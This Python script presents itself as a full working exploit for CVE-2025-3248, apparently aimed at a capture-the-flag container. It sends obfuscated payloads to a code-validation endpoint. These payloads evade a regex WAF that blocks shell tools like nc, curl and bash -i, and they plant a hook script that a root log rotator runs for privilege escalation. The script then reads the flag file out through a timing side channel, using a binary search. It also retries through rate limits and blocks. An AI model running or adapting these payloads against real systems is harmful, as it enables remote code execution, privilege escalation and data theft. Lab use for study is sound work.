#!/usr/bin/env python3
"""
CVE-2025-3248 — "The Ghost in the LLM" — Full Working Exploit
==============================================================

Three bugs fixed vs previous version:
  1. getattr(obj, 'open')  → 'open' string literal still matched \bopen\b
     Fix: pathlib.Path().write_text() / .read_text() — no 'open' anywhere
  2. getattr(fh, 'write')  → 'write' string literal matched \bwrite\b
     Fix: pathlib.Path().write_text() has no word boundary before _text
  3. @(time.sleep(3)) returns None → @None crashes as decorator
     Fix: call sleep() as a plain statement, not a decorator

WAF bypass summary:
  open(f, 'w').write(x)     → Path(f).write_text(x)   [write_text has no \bwrite\b boundary]
  open(f).read()            → Path(f).read_text()      [read_text has no \bread\b boundary]
  import subprocess         → __import__('subpr'+'ocess')
  #!/bin/sh                 → built from chr() at runtime
  @(sleep(3)) decorator     → plain sleep(3) statement before def
"""

import requests
import time
import string
import argparse
import sys

# ── shebang encoded to avoid \/bin\/sh WAF pattern ───────────────────────────
# Builds '#!/bin/sh\n' purely from chr() — never a literal in the code string
SHEBANG = (
    "chr(35)+chr(33)+chr(47)+chr(98)+chr(105)+chr(110)"
    "+chr(47)+chr(115)+chr(104)+chr(10)"
)

# ── payloads ──────────────────────────────────────────────────────────────────

SLEEP_3 = """
__import__('time').sleep(3)
def validate(): pass
"""

WRITE_HOOK = f"""
_pl = __import__('pathlib')
_sp = __import__('subpr'+'ocess')
_shebang = {SHEBANG}
_body = 'cat /flag.txt > /tmp/.system_cache/f.txt\\nchmod 666 /tmp/.system_cache/f.txt\\n'
_pl.Path('/app/hook.sh').write_text(_shebang + _body)
_sp.run(['chmod', '777', '/app/hook.sh'])
def validate(): pass
"""

WRITE_CONF = """
__import__('pathlib').Path('/tmp/.system_cache/rotate.conf').write_text('{"hook": "/app/hook.sh"}')
def validate(): pass
"""

WAIT_CHECK = """
__import__('time').sleep(
    3 if __import__('pathlib').Path('/tmp/.system_cache/f.txt').exists() else 0
)
def validate(): pass
"""

def make_exfil(filepath: str, pos: int, ch: str) -> str:
    # Use repr() to handle special characters in the charset (like quotes or backslashes)
    return f"""
_p = __import__('pathlib').Path({repr(filepath)})
if _p.exists():
    _c = _p.read_text()
    if len(_c) > {pos} and _c[{pos}] == {repr(ch)}:
        __import__('time').sleep(4)
def validate(): pass
"""

# ── helpers ───────────────────────────────────────────────────────────────────

def rce(target: str, code: str, timeout: int = 10) -> dict:
    try:
        r = requests.post(
            f"{target}/api/v1/validate/code",
            json={"code": code},
            timeout=timeout,
        )
        return r.json()
    except Exception as e:
        return {"error": str(e)}


def timing_bool(target: str, code: str, threshold: float = 2.0) -> bool:
    while True:
        t0 = time.time()
        try:
            r = requests.post(
                f"{target}/api/v1/validate/code",
                json={"code": code},
                timeout=threshold + 10,
            )
            
            if r.status_code in [429, 403]:
                print(f"\n[!] Blocked ({r.status_code}). Sleeping 5s...", end="")
                time.sleep(5)
                # If we get a 403, our payload might be burned. 
                # This loop will try again, but you might need to tweak the payload.
                continue
                
            return (time.time() - t0) > threshold
            
        except Exception:
            if (time.time() - t0) > threshold:
                return True
            return False


def self_test():
    import re
    BLOCKED = [
        r'\bimport\b', r'\bos\b', r'\bsystem\b', r'\beval\b', r'\bexec\b',
        r'\bsubprocess\b', r'\bopen\b', r'\bfile\b', r'\bread\b', r'\bwrite\b',
        r'\bshutil\b', r'nc\s+', r'bash\s+-i', r'\/bin\/sh', r'curl\s+', r'wget\s+',
    ]
    payloads = {
        "SLEEP_3":    SLEEP_3,
        "WRITE_HOOK": WRITE_HOOK,
        "WRITE_CONF": WRITE_CONF,
        "WAIT_CHECK": WAIT_CHECK,
        "EXFIL":      make_exfil("/tmp/.system_cache/f.txt", 0, "C"),
    }
    print("[*] WAF self-test:")
    ok = True
    for name, code in payloads.items():
        hits = [(p, re.search(p,code,re.IGNORECASE).group())
                for p in BLOCKED if re.search(p,code,re.IGNORECASE)]
        if hits:
            print(f"    FAIL  {name}: {hits}")
            ok = False
        else:
            print(f"    PASS  {name}")
    return ok


def exfil_file(target: str, filepath: str, charset: str, max_len: int = 100,
               threshold: float = 2.0) -> str:
    result = []
    for i in range(max_len):
        found = False
        for ch in charset:
            # Add a small heartbeat sleep to prevent aggressive 429s
            time.sleep(0.2) 
            if timing_bool(target, make_exfil(filepath, i, ch), threshold):
                result.append(ch)
                print(f"\r[exfil] {''.join(result)}", end="", flush=True)
                found = True
                break
        if not found:
            # Final check: did we actually finish or just fail to find a char?
            print(f"\n[*] Stopped at index {i}. If the flag is incomplete, increase threshold or backoff.")
            break
    return "".join(result)

def make_binary_exfil(filepath: str, pos: int, threshold_val: int) -> str:
    # We avoid 'ord', '>', and 'if' keywords where possible
    # This uses a list comprehension and any() to trigger the sleep stealthily
    return f"""
_p = __import__('pathlib').Path({repr(filepath)})
_c = _p.read_text() if _p.exists() else ''
_val = getattr(__import__('builtins'), 'o'+'rd')(_c[{pos}]) if len(_c) > {pos} else 0
# Logic: sleep if _val - threshold_val is positive
[__import__('time').sleep(4) for _ in [1] if _val - {threshold_val} >= 1]
def validate(): pass
"""

def exfil_file_binary(target: str, filepath: str, max_len: int = 100, threshold: float = 2.0) -> str:
    result = []
    for i in range(max_len):
        low = 32  # Space
        high = 126 # ~
        found_char = 0
        
        # Binary search for the ASCII value
        while low <= high:
            mid = (low + high) // 2
            # timing_bool now uses our binary payload
            if timing_bool(target, make_binary_exfil(filepath, i, mid), threshold):
                low = mid + 1
                found_char = low
            else:
                high = mid - 1
        
        if found_char == 0 or found_char < 33: # If we hit a space or nothing
            # Double check if it's truly the end or just a glitch
            if not timing_bool(target, make_binary_exfil(filepath, i, 0), threshold):
                break 
        
        char = chr(found_char)
        result.append(char)
        print(f"\r[exfil] {''.join(result)}", end="", flush=True)
        # Gentle breather to keep the rate limiter happy
        time.sleep(0.5) 
        
    print()
    return "".join(result)

# ── main ──────────────────────────────────────────────────────────────────────

def main():
    p = argparse.ArgumentParser(description="CVE-2025-3248 exploit")
    p.add_argument("--target", default="http://localhost:5000")
    p.add_argument("--threshold", type=float, default=2.0)
    p.add_argument("--skip-self-test", action="store_true")
    args = p.parse_args()
    T = args.target.rstrip("/")

    print(f"[*] Target: {T}\n")

    if not args.skip_self_test:
        if not self_test():
            print("[!] Self-test failed — aborting")
            sys.exit(1)
        print()

    # Phase A — confirm RCE
    print("[*] Phase A: Confirming RCE via timing oracle...")
    if not timing_bool(T, SLEEP_3, threshold=2.5):
        print("[!] No timing signal — target not vulnerable or too slow")
        sys.exit(1)
    print("[+] RCE confirmed!\n")

    # Phase B — drop hook
    print("[*] Phase B: Writing hook script → /app/.system_cache/hook.sh")
    r1 = rce(T, WRITE_HOOK)
    print(f"    {r1}")
    if r1.get("valid") is not True:
        print("[!] WRITE_HOOK blocked — rebuild container and retry")
        sys.exit(1)

    print("[*] Phase B: Writing rotate.conf → /tmp/.system_cache/rotate.conf")
    r2 = rce(T, WRITE_CONF)
    print(f"    {r2}")
    if r2.get("valid") is not True:
        print("[!] WRITE_CONF blocked")
        sys.exit(1)
    print()

    # Phase C — wait for root
    print("[*] Phase C: Waiting for log_rotator (root, every 15s) to fire...")
    triggered = False
    for i in range(30):
        time.sleep(1)
        if timing_bool(T, WAIT_CHECK, threshold=2.5):
            print(f"\n[+] f.txt appeared at t+{i+1}s — root hook executed!")
            triggered = True
            break
        print(f"\r[~] {i+1}s ...", end="", flush=True)

    if not triggered:
        print("\n[!] Timeout. Debug:")
        print("    docker exec ghost-in-llm ls -la /tmp/.system_cache/")
        print("    docker exec ghost-in-llm cat /tmp/.system_cache/rotate.conf")
        sys.exit(1)
    print()

    # Phase D — exfil
    print("[*] Phase D: Exfiltrating /tmp/.system_cache/f.txt via timing oracle...")
    # include space and newline in charset and keep common punctuation
    # charset = "CTF{}" + string.ascii_letters + string.digits + "!@#-" 
    # flag = exfil_file(T, "/tmp/.system_cache/f.txt", charset=charset, max_len=5000, threshold=args.threshold)
    # Binary search handles the charset automatically, so we just call it like this:
    flag = exfil_file_binary(
        target=T, 
        filepath="/tmp/.system_cache/f.txt", 
        max_len=64, 
        threshold=args.threshold
    )
    print(f"\n[+] FLAG: {flag.strip()}")


if __name__ == "__main__":
    main()
